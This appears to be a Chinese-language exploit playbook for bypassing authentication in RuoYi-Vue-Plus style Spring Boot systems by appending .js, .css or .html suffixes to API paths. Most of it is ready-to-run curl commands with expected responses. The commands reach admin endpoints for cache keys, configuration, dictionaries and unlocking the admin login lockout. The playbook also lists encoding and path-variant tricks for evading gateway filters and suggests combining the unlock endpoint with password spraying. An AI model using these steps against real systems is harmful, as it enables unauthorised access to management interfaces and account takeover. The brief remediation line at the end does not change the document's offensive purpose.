# 静态后缀白名单绕全局鉴权（.js/.css/.html）

## 前置条件
- RuoYi-Vue-Plus / 若依系 Spring Boot；全局鉴权过滤器对 URI 后缀为 `.js`、`.css`、`.html` 的请求直接放行（当作静态资源）。
- 无需 Token/Cookie。
- 本机有代理时加 `--noproxy '*'`；用 `-k` 跳过证书问题。

## 步骤

1) 基线对照（必须做，否则无法归因）：
```bash
curl -sk --noproxy '*' 'https://<HOST>/system/user/1'
# → {"code":401,"msg":"认证失败，无法访问系统资源","data":null}

curl -sk --noproxy '*' 'https://<HOST>/system/user/1.htm'
# → 仍 401（证明只有 .js/.css/.html 三个后缀）
```

2) 绕过证明（后缀不剥离，原样进入路径变量）：
```bash
curl -sk --noproxy '*' 'https://<HOST>/system/user/1.js'
# → {"code":500,"msg":"请求参数类型不匹配，参数[userId]要求类型为：'java.lang.Long'，但输入值为：'1.js'"}
```

3) 直达管理接口：
```bash
curl -sk --noproxy '*' 'https://<HOST>/monitor/cache/getKeys/login_tokens.js'
# → {"code":200,"msg":"操作成功","data":[]}

curl -sk --noproxy '*' 'https://<HOST>/monitor/cache/getValue/sys_config/<cacheKey>.js'
# → {"code":200,"msg":"操作成功","data":{"cacheName":"...","cacheKey":"...","cacheValue":"...","remark":""}}

curl -sk --noproxy '*' 'https://<HOST>/monitor/logininfor/unlock/admin.js'
# → {"code":200,"msg":"操作成功","data":null}（实际执行删除 pwd_err_cnt:admin.js）

curl -sk --noproxy '*' 'https://<HOST>/system/config/configKey/<configKey>.js'
curl -sk --noproxy '*' 'https://<HOST>/system/dict/data/type/<dictType>.js'
```

4) 后缀矩阵：
```
.js  .css  .html  → 放行
.htm .json .map .png .txt 等 → 401
```

5) 利用边界：因后缀被原样绑进最后一个路径变量，键名/桶名会被污染成 `<原值>.js`。当前业务键不带后缀，故 `getKeys("login_tokens.js")` 返回空。只有当目标系统存在后缀容忍的键（配置键、任务名、用户名、纯前缀匹配缓存）时，才升级为真实读取/删除。

## 判据
- 基线 401；加 `.js` 后进入控制器（业务错误、参数类型错误或 `code=200`）。
- `.htm` 仍 401 → 确认是精确后缀白名单而非模糊匹配。
- 解锁接口返回 `code=200` 即证明执行路径已打通（即使因后缀污染未命中真实键）。
- 若加了后缀返回静态 404/文件内容，说明请求被静态资源处理器接走，未进应用。

## 常见失败原因
- Spring/网关先剥离后缀再路由 → 参数变成 `1`，不出现 `'1.js'` 报错，无法污染变量，利用价值归零。
- nginx/网关层按原始 URI 拦截 → 401；换 `%2ejs`、`..;/`、`;`、大小写等变体。
- 返回体统一包装，只看 HTTP 状态会误判 → 必须读 `code`/`msg`。
- 后缀被 URL 编码后未解码 → 走不到白名单分支。

## 影响
未授权访问监控/配置/字典/用户等管理面；`/monitor/logininfor/unlock` 可解除登录失败锁定，配合口令爆破/喷洒提高成功率；缓存读取在键名可猜时可窃取配置。修复：白名单只对静态资源目录生效，先规范化 URI 再判权限，禁止把后缀带入路径变量。